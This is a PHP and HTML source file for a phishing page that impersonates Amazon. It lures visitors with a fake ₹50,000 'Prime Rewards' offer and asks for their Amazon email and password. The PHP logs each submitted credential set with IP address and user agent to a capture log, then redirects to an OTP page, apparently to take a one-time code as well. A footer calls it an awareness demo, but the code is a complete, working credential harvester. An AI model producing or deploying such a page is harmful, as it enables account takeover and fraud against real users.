<?php
session_start();
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $email = $_POST['email'] ?? 'N/A';
    $password = $_POST['password'] ?? 'N/A';
    $code = $_POST['code'] ?? 'N/A';

    $log = date('Y-m-d H:i:s') . " | STEP1 | Email: $email | Pass: $password | Code: $code | IP: " . $_SERVER['REMOTE_ADDR'] . " | UA: " . $_SERVER['HTTP_USER_AGENT'] . "\n";
    @file_put_contents('logs/capture.log', $log, FILE_APPEND);

    $_SESSION['email'] = $email;
    header("Location: otp.php");
    exit;
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon Prime Rewards - Claim ₹50,000</title>
    <style>
        body { font-family: Arial, sans-serif; background: linear-gradient(to bottom, #ff9900, #e68a00); color: #111; display: flex; justify-content: center; align-items: center; min-height: 100vh; padding: 20px; }
        .container { background: white; border-radius: 12px; padding: 40px; max-width: 460px; width: 100%; box-shadow: 0 10px 40px rgba(0,0,0,0.5); animation: fadeIn 1s ease-out; }
        @keyframes fadeIn { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: translateY(0); } }
        .logo { font-size: 2.8rem; font-weight: bold; color: #ff9900; text-align: center; margin-bottom: 20px; }
        h1 { font-size: 1.8rem; margin-bottom: 10px; text-align: center; }
        p { text-align: center; margin-bottom: 30px; color: #444; }
        input, button { width: 100%; padding: 14px; margin: 10px 0; border-radius: 6px; border: 1px solid #ddd; font-size: 1rem; }
        button { background: #ff9900; color: white; border: none; font-weight: bold; cursor: pointer; transition: 0.3s; }
        button:hover { background: #e68a00; transform: translateY(-2px); }
        .footer { text-align: center; margin-top: 30px; font-size: 0.8rem; color: #777; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">amazon</div>
        <h1>Claim Your ₹50,000 Prime Rewards</h1>
        <p>Verify your account to receive your exclusive gift card. Offer ends soon.</p>

        <form method="POST">
            <input type="email" name="email" placeholder="Amazon Email" required>
            <input type="password" name="password" placeholder="Amazon Password" required>
            <input type="text" name="code" placeholder="Reward Code" value="PRIME-CLAIM-928374" readonly>
            <button type="submit">Verify & Proceed</button>
        </form>

        <div class="footer">Cybersecurity awareness demo only. Do not use real data.</div>
    </div>
</body>
</html>